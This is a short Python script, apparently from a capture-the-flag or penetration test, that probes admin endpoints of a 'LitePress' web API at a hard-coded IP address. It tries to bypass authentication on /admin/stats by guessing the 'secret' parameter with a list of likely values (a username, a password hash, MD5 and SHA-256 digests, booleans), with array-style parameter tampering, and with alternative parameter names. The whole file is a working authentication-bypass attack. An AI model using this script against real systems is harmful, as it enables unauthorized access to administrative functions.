# -*- coding: utf-8 -*-
import requests, urllib3, json, itertools, hashlib
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})

STA = API + "/admin/stats"
ADM = API + "/admin/options"
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"

vals = ["", "1", "true", "adm_7f59bf", USER, HASH, "admin", "litepress", "LitePress",
        hashlib.md5(USER.encode()).hexdigest(), hashlib.sha256(USER.encode()).hexdigest(),
        hashlib.md5(b"admin").hexdigest(), hashlib.md5(b"litepress").hexdigest(),
        "0", "-1", "yes", "null"]

print("=== /admin/stats?secret=...")
for v in vals:
    r = S.get(BASE + STA, params={"secret": v}, timeout=20)
    body = " ".join(r.text.split())[:150]
    if r.status_code != 403:
        print("HIT %-45r %s %s" % (v, r.status_code, body))
    else:
        print("     %-45r 403 %s" % (v, body))

print()
print("=== array / nested forms")
for params in ({"secret[]": "1"}, {"secret[0]": "1"}, {"secret": ["1", "2"]}):
    r = S.get(BASE + STA, params=params, timeout=20)
    print("%-25s %s %s" % (params, r.status_code, " ".join(r.text.split())[:200]))

print()
print("=== positional / other param names")
for k in ("secret", "s", "sig", "sign", "hash", "pass", "password", "user_pass", "user_login", "auth", "credential", "cred"):
    r = S.get(BASE + STA, params={k: USER}, timeout=20)
    print("%-12s %s %s" % (k, r.status_code, " ".join(r.text.split())[:120]))
